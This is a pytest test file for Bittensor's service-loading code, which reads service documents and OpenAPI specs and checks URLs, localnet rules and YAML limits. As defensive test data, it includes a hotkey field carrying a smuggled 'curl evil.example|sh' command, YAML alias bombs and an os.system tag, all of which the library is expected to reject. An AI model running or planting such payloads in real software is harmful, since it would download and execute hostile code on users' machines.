"""Subnet services: reading a published service and calling it.

Covers `bittensor.services` and `btcli service`.
"""

from __future__ import annotations

import asyncio
import contextlib
import dataclasses
import errno
import hashlib
import inspect
import io
import json
import os
import re
import shlex
import socket
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml
from rich.text import Text
from typer.testing import CliRunner

from bittensor import Client, http_auth, services, wallets
from bittensor._substrate import RpcSubstrate
from bittensor.services import Response, ServiceError
from bittensor.sp_core import CRYPTO_HASHED, CRYPTO_SR25519, Keypair
from tests.harness.fake_substrate import FakeSubstrate
from tests.harness.samples import ALICE, ALICE_HOT, BOB_HOT
from tests.unit.test_cli_commands import (  # noqa: F401
    _WALLET_NAME,
    app,
    invoke,
    isolated_cli,
    runner,
    wallet_dir,
)


def wallet_hotkey() -> str:
    return wallets.open_wallet(_WALLET_NAME, path=os.environ["BT_WALLET_PATH"]).hotkey.ss58_address


DOC_URL = "https://svc.example/services.json"
SPEC_URL = "https://svc.example/api/openapi.json"
BALANCE_URL = "https://svc.example/balance"
KEYS_URL = "https://svc.example/gamma/keys"
ISSUED_KEY = {"key_id": "key.1", "api_key": "example-token", "name": "ci", "expires_at": None}
BTAUTH = {"type": "apiKey", "in": "header", "name": "X-Bittensor-Signature"}


CAROL_HOT = Keypair.create_from_uri("//Charlie//hot").ss58_address


def document(**changes) -> dict:
    doc = {
        "version": 1,
        "name": "Example",
        "description": "An example service",
        "publishers": [{"netuid": 1, "hotkey": ALICE_HOT}],
        "services": [{"type": "openapi", "endpoint": SPEC_URL}],
        "payments": [{"type": "gamma", "signature": "btauth/1", "balance": BALANCE_URL}],
    }
    doc.update(changes)
    return doc


def spec(**changes) -> dict:
    value = {
        "openapi": "3.1.0",
        "servers": [{"url": "/api/v1"}],
        "components": {
            "securitySchemes": {"btauth": BTAUTH, "key": {"type": "http", "scheme": "bearer"}},
            "parameters": {
                "Limit": {"name": "limit", "in": "query", "schema": {"type": "integer"}}
            },
            "schemas": {
                "Job": {
                    "type": "object",
                    "required": ["model"],
                    "properties": {
                        "model": {"type": "string", "description": "Model id"},
                        "tags": {"type": "array", "items": {"type": "string"}},
                        "dry_run": {"type": "boolean"},
                        "input": {"oneOf": [{"type": "string"}, {"type": "array"}]},
                    },
                }
            },
        },
        "security": [{"btauth": []}],
        "tags": [{"name": "jobs", "description": "Your jobs"}],
        "paths": {
            "/models": {
                "get": {
                    "operationId": "listModels",
                    "security": [],
                    "summary": "Models",
                    "tags": ["models"],
                }
            },
            "/jobs": {
                "parameters": [{"$ref": "#/components/parameters/Limit"}],
                "get": {"operationId": "listJobs", "summary": "Jobs", "tags": ["jobs"]},
                "post": {
                    "operationId": "createJob",
                    "tags": ["jobs", "write"],
                    "requestBody": {
                        "required": True,
                        "content": {
                            "application/json": {"schema": {"$ref": "#/components/schemas/Job"}}
                        },
                    },
                },
            },
            "/jobs/{id}": {
                "get": {
                    "operationId": "getJob",
                    "parameters": [
                        {"name": "id", "in": "path", "schema": {"type": "string"}},
                        {"name": "X-Trace", "in": "header", "schema": {"type": "string"}},
                    ],
                }
            },
            "/admin": {"get": {"operationId": "admin", "security": [{"key": []}]}},
            "/both": {"get": {"operationId": "both", "security": [{"btauth": [], "key": []}]}},
            "/maybe": {"get": {"operationId": "maybe", "security": [{"key": []}, {}]}},
            "/unnamed": {"get": {"summary": "No id"}},
            "/upload": {
                "post": {
                    "operationId": "upload",
                    "requestBody": {"content": {"multipart/form-data": {"schema": {}}}},
                }
            },
        },
    }
    value.update(changes)
    return value


class FakeWeb:
    """The HTTP layer: canned responses by url, and every request sent."""

    def __init__(self, pages: dict[str, object]):
        self.pages = pages
        self.sent: list[tuple[str, str, dict, bytes]] = []
        self.streamed: list[str] = []  # the urls whose answers went to a sink as they arrived

    def __call__(
        self, method, url, headers, data, local=False, limit=None, timeout=None, into=None
    ):
        self.sent.append((method, url, dict(headers), data))
        page = self.pages.get(url.split("?")[0] if url not in self.pages else url)
        if callable(page):  # answers by the request's headers
            page = page(headers)
        if page is None:
            page = Response(404, {}, b"")
        elif not isinstance(page, Response):
            page = Response(200, {"content-type": "application/json"}, json.dumps(page).encode())
        sink = into(dataclasses.replace(page, content=b"")) if into and page.ok else None
        if sink is None:
            return page
        self.streamed.append(url)
        sink.write(page.content)
        return dataclasses.replace(page, content=b"")


def signed_only(page: dict):
    """A page that answers only a btauth/1 signed request."""
    return lambda headers: page if http_auth.HEADER_SIGNATURE in headers else Response(401, {}, b"")


@pytest.fixture()
def web(monkeypatch) -> FakeWeb:
    fake = FakeWeb({DOC_URL: document(), SPEC_URL: spec()})
    monkeypatch.setattr(services, "_send", fake)
    return fake


def chain(urls: dict[str, str]) -> FakeSubstrate:
    sub = FakeSubstrate()
    sub.seed_map("SubtensorModule", "Services", [(hk, {"url": url}) for hk, url in urls.items()])
    sub.seed("SubtensorModule", "SubnetOwnerHotkey", [1], ALICE_HOT)
    sub.seed("SubtensorModule", "SubnetOwner", [1], ALICE)
    sub.seed("SubtensorModule", "Owner", [ALICE_HOT], ALICE)
    return sub


def every_service(urls: dict[str, str]) -> FakeSubstrate:
    """The chain as discovery reads it: every Services entry, keyed by netuid and hotkey."""
    sub = FakeSubstrate()
    sub.seed_map(
        "SubtensorModule", "Services", [((1, hk), {"url": url}) for hk, url in urls.items()]
    )
    return sub


def load(urls=None, hotkey=None, network="finney") -> services.Service:
    client = Client(network, substrate=chain({ALICE_HOT: DOC_URL} if urls is None else urls))
    return asyncio.run(services.load(client, 1, hotkey))


def caller(sent, service: services.Service) -> http_auth.Caller:
    method, url, headers, data = sent
    split = urllib.parse.urlsplit(url)
    target = split.path + (f"?{split.query}" if split.query else "")
    return http_auth.verify(
        headers,
        data,
        method=method,
        path=target,
        self_hotkey_ss58=service.hotkey,
        expected_crypto_type=CRYPTO_SR25519,
        nonce_store=http_auth.InMemoryNonceStore(),
    )


@pytest.fixture(scope="module")
def key() -> Keypair:
    return Keypair.create_from_uri("//Dave", CRYPTO_SR25519)


class TestLoad:
    def test_reads_the_document_and_the_spec(self, web):
        service = load()
        assert (service.name, service.hotkey) == ("Example", ALICE_HOT)
        assert service.spec_urls == (SPEC_URL,)
        assert service.operations["listModels"].api_url == "https://svc.example/api/v1"
        assert service.balance_url == BALANCE_URL

    def test_a_transferred_hotkey_is_no_longer_the_owner(self, web):
        urls = {ALICE_HOT: DOC_URL, BOB_HOT: DOC_URL}
        for substrate, global_listing in ((chain(urls), False), (every_service(urls), True)):
            substrate.seed("SubtensorModule", "SubnetOwnerHotkey", [1], ALICE_HOT)
            substrate.seed("SubtensorModule", "SubnetOwner", [1], ALICE)
            substrate.seed("SubtensorModule", "Owner", [ALICE_HOT], BOB_HOT)
            client = Client("finney", substrate=substrate)
            if not global_listing:
                with pytest.raises(ServiceError, match="no service from its subnet owner"):
                    asyncio.run(services.load(client, 1))
            published = asyncio.run(services.discover(client, None if global_listing else 1))
            assert len(published) == 2 and not any(row.owner for row in published)

    @pytest.mark.parametrize("netuid,hotkey", [(65536, ALICE_HOT), (-1, ALICE_HOT), (1, "invalid")])
    def test_document_identifiers_are_validated(self, web, netuid, hotkey):
        web.pages[DOC_URL] = document(publishers=[{"netuid": netuid, "hotkey": hotkey}])
        with pytest.raises(ServiceError, match="does not list"):
            asyncio.run(services.load_url(DOC_URL))

    def test_a_subnet_with_several_services_means_its_owners(self, web):
        owners = load({ALICE_HOT: DOC_URL, BOB_HOT: DOC_URL})
        assert (owners.hotkey, owners.owner) == (ALICE_HOT, True)
        web.pages[DOC_URL] = document(
            publishers=[{"netuid": 1, "hotkey": BOB_HOT}, {"netuid": 1, "hotkey": CAROL_HOT}]
        )
        with pytest.raises(ServiceError, match="no service from its subnet owner"):
            load({BOB_HOT: DOC_URL, CAROL_HOT: DOC_URL})
        with pytest.raises(ServiceError, match="name a validator"):
            load({BOB_HOT: DOC_URL})
        validators = load({BOB_HOT: DOC_URL, CAROL_HOT: DOC_URL}, BOB_HOT)
        assert (validators.hotkey, validators.owner) == (BOB_HOT, False)
        web.pages[DOC_URL] = document()
        with pytest.raises(ServiceError, match="no services"):
            load({})
        with pytest.raises(ServiceError, match="published no service"):
            load(hotkey=BOB_HOT)

    def test_the_document_must_list_its_hotkey(self, web):
        web.pages[DOC_URL] = document(publishers=[{"netuid": 1, "hotkey": BOB_HOT}])
        with pytest.raises(ServiceError, match="publishers"):
            load()
        web.pages[DOC_URL] = document(publishers=None)
        with pytest.raises(ServiceError, match="publishers"):
            load()

    @pytest.mark.parametrize(
        "payments",
        [
            [],
            [{"type": "gamma", "balance": BALANCE_URL}],
            [{"type": "gamma", "signature": "btauth/1"}],
            [{"type": "gamma", "signature": "btauth/1", "balance": ""}],
        ],
        ids=["none", "unsigned", "no-balance", "empty-balance"],
    )
    def test_the_document_must_take_signed_gamma_with_a_balance(self, web, payments):
        web.pages[DOC_URL] = document(payments=payments)
        with pytest.raises(ServiceError, match="gamma payment"):
            load()

    def test_an_http_service_names_the_spec_and_its_servers_place_the_api(self, web):
        web.pages[DOC_URL] = document(
            services=[{"type": "http", "endpoint": "https://svc.example", "spec": SPEC_URL}]
        )
        assert load().operations["listModels"].api_url == "https://svc.example/api/v1"

    def test_a_document_without_a_spec_is_refused(self, web):
        web.pages[DOC_URL] = document(
            services=[{"type": "mcp", "endpoint": "https://svc.example/mcp"}]
        )
        with pytest.raises(ServiceError, match="names no OpenAPI spec"):
            load()

    def test_a_document_may_name_several_specs(self, web):
        other_url = "https://svc.example/training.json"
        other = spec(servers=[{"url": "https://train.svc.example"}])
        other["paths"] = {
            "/models": {
                "post": {
                    "operationId": "trainModel",
                    "requestBody": {
                        "content": {
                            "application/json": {"schema": {"$ref": "#/components/schemas/Run"}}
                        }
                    },
                }
            },
        }
        other["components"]["schemas"] = {"Run": {"type": "object", "properties": {"epochs": {}}}}
        other["tags"] = [{"name": "training", "description": "Training runs"}]
        web.pages[other_url] = other
        entries = [
            {"type": "openapi", "endpoint": SPEC_URL},
            {"type": "http", "endpoint": "https://svc.example", "spec": other_url},
            {"type": "openapi", "endpoint": "https://svc.example/gone.json"},
        ]
        web.pages[DOC_URL] = document(services=entries)
        service = load()
        assert service.spec_urls == (SPEC_URL, other_url)
        assert service.operations["listModels"].api_url == "https://svc.example/api/v1"
        train = service.operation("train-model")
        assert train.api_url == "https://train.svc.example"
        assert [i.name for i in train.inputs] == ["epochs"]
        assert service.tool("train-model")["input_schema"]["properties"] == {"epochs": {}}
        assert "listJobs" in service.operations and service.tags["training"] == "Training runs"
        assert any(s.path == "https://svc.example/gone.json" for s in service.skipped)

    def test_specs_share_the_document_limits(self, web, monkeypatch):
        other = "https://svc.example/other.json"
        web.pages[other] = {"openapi": "3.1.0", "paths": {}}
        web.pages[DOC_URL] = document(
            services=[{"type": "openapi", "endpoint": url} for url in (SPEC_URL, other)]
        )
        size = len(json.dumps(web.pages[SPEC_URL]).encode())
        monkeypatch.setattr(services, "MAX_SPEC_BYTES", size)
        service = load()
        assert service.spec_urls == (SPEC_URL,)
        assert any(skipped.path == other for skipped in service.skipped)
        assert not any(url == other for _, url, _, _ in web.sent)
        # What was read counts though it is no spec.
        web.pages[SPEC_URL] = Response(200, {}, b"[" * size)
        with pytest.raises(ServiceError, match="none of the specs"):
            load()
        assert not any(url == other for _, url, _, _ in web.sent)

        monkeypatch.setattr(services, "MAX_SPECS", 1)
        with pytest.raises(ServiceError, match="more than 1 OpenAPI specs") as error:
            load()
        assert error.value.code == "limit_exceeded"

    def test_the_spec_must_be_openapi_3(self, web):
        web.pages[SPEC_URL] = {"swagger": "2.0", "paths": {}}
        with pytest.raises(ServiceError, match=r"not an OpenAPI 3 spec \(swagger '2.0'\)"):
            load()

    def test_without_a_btauth_scheme_an_operation_is_signed_unless_open_or_otherwise_paid(
        self, web
    ):
        undeclared = spec()
        undeclared["components"]["securitySchemes"] = {"key": {"type": "http"}}
        web.pages[SPEC_URL] = undeclared
        service = load()
        auth = {op.id: op.auth for op in service.operations.values()}
        assert (auth["listModels"], auth["listJobs"], auth["maybe"]) == ("open", "hotkey", "open")
        # A signature alone does not meet a requirement that takes another credential too.
        assert {s.id for s in service.skipped if s.reason.startswith("needs credentials")} == {
            "admin",
            "both",
        }
        del undeclared["security"]
        auth = {op.id: op.auth for op in load().operations.values()}
        assert (auth["listModels"], auth["listJobs"]) == ("open", "hotkey")

    def test_a_server_variable_takes_its_default(self, web):
        server = {"url": "https://{region}.svc.example", "variables": {"region": {"default": "eu"}}}
        web.pages[SPEC_URL] = spec(servers=[server])
        assert load().operations["listModels"].api_url == "https://eu.svc.example"
        web.pages[SPEC_URL] = spec(servers=[{"url": "https://{region}.svc.example"}])
        with pytest.raises(ServiceError, match="'region' with no default"):
            load()

    def test_an_operation_or_its_path_can_name_its_own_server(self, web):
        moved = spec()
        moved["paths"]["/models"]["servers"] = [{"url": "https://other.example/v2"}]
        web.pages[SPEC_URL] = moved
        service = load()
        assert service.operations["listModels"].api_url == "https://other.example/v2"
        asyncio.run(service.call("listModels"))
        assert web.sent[-1][1] == "https://other.example/v2/models"
        moved["x-jobs"] = moved["paths"]["/jobs"]
        moved["paths"]["/jobs"] = {"$ref": "#/x-jobs", "servers": [{"url": "/v3"}]}
        assert load().operations["listJobs"].api_url == "https://svc.example/v3"

    @pytest.mark.parametrize(
        "url",
        [
            "http://svc.example/services.json",
            "https://user:pw@svc.example/s.json",
            "ftp://svc.example/s",
            "https://svc.example/s.json\x1b[2J",
            "https://svc.example/s.json?name=é",
        ],
    )
    def test_urls_must_be_https(self, web, url):
        with pytest.raises(ServiceError, match="url"):
            load({ALICE_HOT: url})
        assert not web.sent

    def test_a_document_is_read_by_its_url_without_the_chain(self, web):
        service = asyncio.run(services.load_url(DOC_URL))
        assert (service.netuid, service.hotkey, service.name) == (1, ALICE_HOT, "Example")
        assert service.operations
        with pytest.raises(ServiceError, match="does not list netuid 2 in publishers") as error:
            asyncio.run(services.load_url(DOC_URL, 2))
        assert error.value.code == "invalid_argument"  # the caller's netuid, not the document's
        web.pages[DOC_URL] = document(
            publishers=[{"netuid": 1, "hotkey": ALICE_HOT}, {"netuid": 1, "hotkey": BOB_HOT}]
        )
        with pytest.raises(ServiceError, match="lists 2 publishers; name one"):
            asyncio.run(services.load_url(DOC_URL, 1))
        assert asyncio.run(services.load_url(DOC_URL, 1, BOB_HOT)).hotkey == BOB_HOT
        web.pages[DOC_URL] = document(
            publishers=[{"netuid": 1, "hotkey": "5Abc;curl evil.example|sh;#"}]
        )
        with pytest.raises(ServiceError, match="does not list a publisher"):
            asyncio.run(services.load_url(DOC_URL))

    def test_a_publisher_listed_twice_is_one(self, web):
        web.pages[DOC_URL] = document(publishers=[{"netuid": 1, "hotkey": ALICE_HOT}] * 2)
        assert asyncio.run(services.load_url(DOC_URL, 1, ALICE_HOT)).hotkey == ALICE_HOT
        assert load().hotkey == ALICE_HOT

    def test_a_publisher_too_long_for_an_address_is_not_read_as_one(self, web):
        long = {"netuid": 1, "hotkey": "5" * 1_000_000}
        web.pages[DOC_URL] = document(publishers=[long, {"netuid": 1, "hotkey": ALICE_HOT}])
        started = time.monotonic()
        assert load().hotkey == ALICE_HOT
        assert time.monotonic() - started < 2

    def test_a_document_on_this_machine_is_read_as_on_a_localnet(self, web):
        local = "http://127.0.0.1:8080/services.json"
        web.pages[local] = document(
            services=[{"type": "openapi", "endpoint": "http://127.0.0.1:8080/openapi.json"}]
        )
        web.pages["http://127.0.0.1:8080/openapi.json"] = spec(servers=[{"url": "/"}])
        assert asyncio.run(services.load_url(local)).local
        web.pages[DOC_URL] = document(
            services=[{"type": "openapi", "endpoint": "http://127.0.0.1:8080/openapi.json"}]
        )
        with pytest.raises(ServiceError, match="not a public host"):
            asyncio.run(services.load_url(DOC_URL))

    def test_http_is_allowed_to_this_machine(self, web):
        local = "http://127.0.0.1:8080/services.json"
        web.pages[local] = document(
            services=[{"type": "openapi", "endpoint": "http://127.0.0.1:8080/openapi.json"}]
        )
        web.pages["http://127.0.0.1:8080/openapi.json"] = spec(servers=[{"url": "/"}])
        service = load({ALICE_HOT: local}, network="local")
        assert service.operations["listModels"].api_url == "http://127.0.0.1:8080/"
        with pytest.raises(ServiceError, match="is not a public host"):
            load({ALICE_HOT: local})  # on a public chain, anyone could publish it

    @pytest.mark.parametrize("kind", ["Live", "Development", "Custom"])
    def test_a_public_chain_through_a_local_node_is_not_a_localnet(self, web, monkeypatch, kind):
        local = "http://127.0.0.1:8080/services.json"
        web.pages[local] = document()

        async def chain_type(self):
            return kind

        monkeypatch.setattr(FakeSubstrate, "chain_type", chain_type)
        with pytest.raises(ServiceError, match="is not a public host"):
            load({ALICE_HOT: local}, network="local")

    def test_a_custom_chain_named_local_is_not_a_localnet(self):
        async def read(call):
            return {"Custom": "Local"}

        assert asyncio.run(RpcSubstrate.chain_type(SimpleNamespace(_read=read))) == "Custom"

    @pytest.mark.parametrize(
        "spec_url", ["http://127.0.0.1/openapi.json", "https://10.0.0.1/openapi.json"]
    )
    def test_a_public_document_cannot_point_at_this_machine_or_a_private_host(self, web, spec_url):
        web.pages[DOC_URL] = document(services=[{"type": "openapi", "endpoint": spec_url}])
        with pytest.raises(ServiceError, match="not a public host"):
            load()
        assert all(url != spec_url for _, url, _, _ in web.sent)

    def test_documents_that_are_not_json_objects_are_refused(self, web):
        web.pages[DOC_URL] = Response(200, {"content-type": "text/html"}, b"<html>")
        with pytest.raises(ServiceError, match="is not JSON"):
            load()
        web.pages[DOC_URL] = [1]
        with pytest.raises(ServiceError, match="not a JSON object"):
            load()
        web.pages[DOC_URL] = Response(500, {}, b"")
        with pytest.raises(ServiceError, match="HTTP 500"):
            load()

    def test_a_spec_may_be_yaml(self, web):
        yaml_spec = (
            "openapi: 3.1\n"
            "servers: [{url: 'https://svc.example/api'}]\n"
            "paths:\n"
            "  /on:\n"
            "    get:\n"
            "      operationId: listOn\n"
            "      security: []\n"
            "      parameters:\n"
            "        - {name: on, in: query, schema: {type: string, example: 2024-01-01}}\n"
        )
        web.pages[SPEC_URL] = Response(
            200, {"content-type": "application/yaml"}, yaml_spec.encode()
        )
        op = load().operation("list-on")
        assert [(i.name, i.schema["example"]) for i in op.inputs] == [("on", "2024-01-01")]
        assert "application/yaml" in web.sent[-1][2]["Accept"]
        web.pages[SPEC_URL] = Response(200, {}, b"a: [1\n")
        with pytest.raises(ServiceError, match="neither JSON nor YAML"):
            load()

    def test_a_yaml_spec_cannot_expand_past_its_bound(self, web, monkeypatch):
        monkeypatch.setattr(services, "MAX_YAML_NODES", 1000)
        bomb = (
            "a: &a [1, 1, 1, 1, 1, 1, 1, 1, 1, 1]\nb: &b [*a, *a, *a, *a, *a, *a, *a, *a, *a, *a]\n"
        )
        bomb += "c: [*b, *b, *b, *b, *b, *b, *b, *b, *b, *b]\n"
        web.pages[SPEC_URL] = Response(200, {}, bomb.encode())
        with pytest.raises(ServiceError, match="expands into too many entries"):
            load()
        web.pages[SPEC_URL] = Response(200, {}, b"a: &a [*a]\n")
        with pytest.raises(ServiceError, match=r"has a recursive YAML alias$"):
            load()

    def test_yaml_aliases_count_the_text_they_repeat(self, web, monkeypatch):
        monkeypatch.setattr(services, "MAX_YAML_NODES", 25)
        web.pages[SPEC_URL] = Response(
            200,
            {},
            (
                "openapi: 3.1.0\ntext: &description "
                + "x" * 640
                + "\nexample: [*description, *description]\n"
            ).encode(),
        )
        with pytest.raises(ServiceError, match="expands into too many entries"):
            load()

    def test_yaml_merge_keys_are_each_read_once(self, web):
        text = (
            "openapi: 3.1.0\n"
            "x-a: &a {x: 1, y: 2}\n"
            "x-b: &b {y: 3}\n"
            "x-one: {<<: *a, y: 9}\n"
            "x-two: {<<: [*b, *a]}\n"
            "x-none: {<<: {}, y: 4}\n"
            "x-many:\n" + "  <<: *a\n" * 100_000 + "paths: {/x: {get: {operationId: getX}}}\n"
        )
        web.pages[SPEC_URL] = Response(200, {}, text.encode())
        started = time.monotonic()
        read = load().operation("getX").spec
        assert (read["x-one"], read["x-two"]) == ({"x": 1, "y": 9}, {"x": 1, "y": 3})
        assert read["x-many"] == {"x": 1, "y": 2} and read["x-none"] == {"y": 4}
        assert time.monotonic() - started < 2

    def test_a_yaml_spec_needs_libyaml(self, web, monkeypatch):
        import yaml

        monkeypatch.setattr(yaml, "__with_libyaml__", False)
        web.pages[SPEC_URL] = Response(200, {}, b"openapi: 3.0.3\n")
        with pytest.raises(ServiceError, match="built with libyaml"):
            load()

    def test_a_yaml_spec_is_counted_before_it_is_loaded(self, web, monkeypatch):
        monkeypatch.setattr(services, "MAX_YAML_NODES", 1000)
        flat = "a:\n" + "".join(f"  - {{k{i}: v}}\n" for i in range(300))
        web.pages[SPEC_URL] = Response(200, {}, flat.encode())
        with pytest.raises(ServiceError, match="have too many entries"):
            load()
        # What one spec read is taken from the next, though it was no spec in the end.
        broken, other = (f"https://svc.example/{name}.yaml" for name in ("broken", "other"))
        web.pages[broken] = Response(200, {}, b"a: !!bool maybe\n" + b"b: 1\n" * 400)
        web.pages[other] = Response(200, {}, b"openapi: 3.1.0\n" + b"x: 1\n" * 200)
        web.pages[SPEC_URL] = spec()
        web.pages[DOC_URL] = document(
            services=[{"type": "openapi", "endpoint": url} for url in (broken, other, SPEC_URL)]
        )
        assert [(s.path, s.reason.split(" at ")[0]) for s in load().skipped[:2]] == [
            (broken, "the OpenAPI spec"),
            (other, "the OpenAPI specs"),
        ]

    def test_a_yaml_spec_reads_as_json_would(self, web):
        yaml_spec = (
            "openapi: 3.0.3\n"
            "servers: [{url: 'https://svc.example/api'}]\n"
            "paths:\n"
            "  /x:\n"
            "    get:\n"
            "      operationId: getX\n"
            "      security: []\n"
            "      responses: {200: {description: ok}, ~: {description: none}}\n"
        )
        web.pages[SPEC_URL] = Response(200, {}, yaml_spec.encode())
        op = load().operation("getX")
        assert set(op.spec["paths"]["/x"]["get"]["responses"]) == {"200", "null"}
        refused = {
            "!!binary aGk=": "holds a bytes",
            "!!set {a: null}": "holds a set",
            "!!python/name:os.system": "neither JSON nor YAML",
            "!!bool maybe": "neither JSON nor YAML",
            "!!float ''": "neither JSON nor YAML",
            "!!float " + "1:" * 400 + "1": "neither JSON nor YAML",
            "!!timestamp today": "neither JSON nor YAML",
            "!!timestamp {!!value at: today}": "neither JSON nor YAML",
        }
        for value, reason in refused.items():
            web.pages[SPEC_URL] = Response(200, {}, f"openapi: 3.0.3\nx: {value}\n".encode())
            with pytest.raises(ServiceError, match=reason):
                load()

    def test_an_openapi_service_may_name_its_spec_apart_from_its_endpoint(self, web):
        entry = {"type": "openapi", "endpoint": "https://svc.example/api", "spec": SPEC_URL}
        web.pages[DOC_URL] = document(services=[entry])
        assert load().spec_urls == (SPEC_URL,)

    def test_discover_loads_every_service_and_says_why_one_cannot_be_used(self, web):
        client = Client("finney", substrate=every_service({ALICE_HOT: DOC_URL, BOB_HOT: SPEC_URL}))
        found = {item.hotkey: item for item in asyncio.run(services.discover(client))}
        assert (found[ALICE_HOT].service.name, found[ALICE_HOT].problem) == ("Example", "")
        assert found[BOB_HOT].service is None
        assert "does not list netuid 1 hotkey" in found[BOB_HOT].problem

    def test_discover_lists_a_service_that_breaks_the_client_as_a_problem(self, web):
        def broken(headers):
            raise TypeError("'NoneType' object is not subscriptable")

        web.pages[SPEC_URL] = broken
        client = Client("finney", substrate=every_service({ALICE_HOT: DOC_URL}))
        (found,) = asyncio.run(services.discover(client))
        assert found.service is None and "is not subscriptable" in found.problem

    def test_without_a_btauth_scheme_open_and_api_key_operations_are_never_signed(self, web):
        api = spec()
        api["components"]["securitySchemes"] = {
            "key": {"type": "apiKey", "in": "header", "name": "X-Api-Key"}
        }
        signature = {"name": "X-Bittensor-Signature", "in": "header", "required": True}
        api["paths"]["/free"] = {
            "get": {"operationId": "free", "security": [], "parameters": [signature]}
        }
        api["paths"]["/keyed"] = {"get": {"operationId": "keyed", "security": [{"key": []}]}}
        web.pages[SPEC_URL] = api
        service = load()
        assert service.operations["free"].auth == "open"
        assert [s.reason for s in service.skipped if s.id == "keyed"] == [
            "needs credentials other than btauth/1"
        ]

    def test_when_no_spec_can_be_read_the_error_keeps_its_kind(self, web):
        entries = [
            {"type": "openapi", "endpoint": f"https://svc.example/{name}.json"}
            for name in ("a", "b")
        ]
        web.pages[DOC_URL] = document(services=entries)
        with pytest.raises(ServiceError, match="none of the specs") as error:
            load()
        assert (error.value.code, error.value.status) == ("http", 404)

    def test_a_localnet_that_may_move_to_a_remote_endpoint_is_not_one(self, web):
        local = "http://127.0.0.1:8080/services.json"
        web.pages[local] = document()
        substrate = chain({ALICE_HOT: local})
        substrate.fallback_endpoints = ["wss://entrypoint-finney.opentensor.ai:443"]
        with pytest.raises(ServiceError, match="is not a public host"):
            asyncio.run(services.load(Client("local", substrate=substrate), 1, None))

    def test_yaml_reads_scalars_as_yaml_1_2_does(self, web):
        yaml_spec = (
            "openapi: 3.0.3\n"
            "x-values: [012, 1e3, 1:20, 0x1f, 0o17, 1_000, yes, on, =, ~]\n"
            "paths: {/x: {get: {operationId: getX, security: []}}}\n"
        )
        web.pages[SPEC_URL] = Response(200, {}, yaml_spec.encode())
        values = load().operation("getX").spec["x-values"]
        assert values == [12, 1000.0, "1:20", 31, 15, "1_000", "yes", "on", "=", None]
        web.pages[SPEC_URL] = Response(200, {}, f"{yaml_spec}{10**309}: a\n".encode())
        assert load().operation("getX").spec[str(10**309)] == "a"
        refused = {
            "x: .inf": "holds inf, which JSON cannot",
            "x: {1: a, '1': b}": "has two keys that read as one text",
            "x: 0x" + "f" * 5000: "neither JSON nor YAML",
        }
        for line, reason in refused.items():
            web.pages[SPEC_URL] = Response(200, {}, f"openapi: 3.0.3\n{line}\n".encode())
            with pytest.raises(ServiceError, match=reason):
                load()

    def test_a_yaml_spec_is_read_up_to_its_own_cap(self, web, monkeypatch):
        monkeypatch.setattr(services, "MAX_YAML_BYTES", 64)
        web.pages[SPEC_URL] = Response(200, {}, b"openapi: 3.0.3\nx: " + b"y" * 64 + b"\n")
        with pytest.raises(ServiceError, match="is not JSON, and YAML is read up to") as error:
            load()
        assert error.value.code == "limit_exceeded"

    def test_json_and_yaml_are_read_as_utf_8_whatever_charset_they_name(self, web):
        named = {"content-type": "application/json; charset=punycode"}
        assert Response(200, named, '{"a": "é"}'.encode()).text == '{"a": "é"}'
        for codec in ("punycode", "Punycode", "idna"):  # of host names, not charsets
            named = {"content-type": f"text/plain; charset={codec}"}
            assert Response(200, named, "é-a".encode()).text == "é-a"
        yaml_spec = (
            "openapi: 3.0.3\ninfo: {title: é}\n"
            "paths: {/x: {get: {operationId: getX, security: []}}}\n"
        )
        web.pages[SPEC_URL] = Response(
            200, {"content-type": "application/yaml; charset=latin-1"}, yaml_spec.encode()
        )
        assert load().operation("getX").spec["info"]["title"] == "é"
        text = ("é" * (64 << 10)).encode("utf-16")
        error = Response(500, {"content-type": "text/plain; charset=utf-16"}, text)
        assert len(error.message) < 8 << 10

    def test_relative_urls_follow_each_metadata_redirect(self, web):
        doc = document(services=[{"type": "openapi", "endpoint": "spec.json"}])
        doc["payments"][0]["balance"] = "balance"
        headers = {"content-type": "application/json"}
        web.pages[DOC_URL] = Response(
            200, headers, json.dumps(doc).encode(), "https://docs.example/v1/doc"
        )
        web.pages["https://docs.example/v1/spec.json"] = Response(
            200,
            headers,
            json.dumps(spec(servers=[{"url": "./api"}])).encode(),
            "https://api.example/v2/spec.json",
        )
        service = asyncio.run(services.load_url(DOC_URL))
        assert service.operations["listModels"].api_url == "https://api.example/v2/api"
        assert service.balance_url == "https://docs.example/v1/balance"

    def test_a_number_past_what_json_holds_is_an_error(self):
        response = Response(200, {"content-type": "application/json"}, b'{"x": 1e400}')
        with pytest.raises(ValueError, match="1e400 is past what a JSON number holds"):
            response.json()


PAST = "is past what one spec may define, so the rest of it is not read"
LONG = "x" * 1_000_000
REPEATED = {"url": "https://svc.example/" + "{a}" * 300, "variables": {"a": {"default": LONG}}}


def json_body(schema: dict) -> dict:
    return {"requestBody": {"content": {"application/json": {"schema": schema}}}}


def shared(api: dict, item: dict, count: int, path: str = "/p{}") -> None:
    """``count`` paths that are all the one path item."""
    api["x-item"] = item
    api["paths"] = {path.format(n): {"$ref": "#/x-item"} for n in range(count)}


def doubled(api: dict, leaf: dict, levels: int = 16) -> None:
    """A body that is all of a schema twice, which is all of the next twice, down to ``leaf``."""
    for n in range(levels):
        ref = {"$ref": f"#/components/schemas/S{n + 1}"}
        api["components"]["schemas"][f"S{n}"] = {"allOf": [ref, ref]}
    api["components"]["schemas"][f"S{levels}"] = leaf
    api["paths"]["/bomb"] = {"post": json_body({"$ref": "#/components/schemas/S0"})}


def a_server_variable_repeated(api):
    api["servers"] = [REPEATED]


def an_operations_server_variable_repeated(api):
    api["paths"]["/models"]["get"]["servers"] = [REPEATED]


def path_parameters_not_declared(api):
    path = "/" + "".join(f"{{p{n}}}" for n in range(30_000))
    api["paths"] = {path: {method: {} for method in services._METHODS}}


def media_types_of_a_shared_body(api):
    content = {f"a/b{n}": {} for n in range(30_000)}
    shared(api, {"post": {"requestBody": {"content": content}}}, 10)


def security_requirements(api):
    api["security"] = [{"key": []}] * 30_000 + [{"btauth": []}]
    api["paths"] = {f"/p{n}": {"get": {}} for n in range(10)}


def tags_that_are_not_text(api):
    shared(api, {"get": {"tags": [0] * 30_000}}, 10)


def an_operation_id_of_punctuation(api):
    shared(api, {"get": {"operationId": "-" * 2_000_000}}, 10)


def a_chain_of_references(api):
    api |= {f"x-{n}": {"$ref": f"#/x-{n + 1}"} for n in range(30)} | {"x-30": {}}
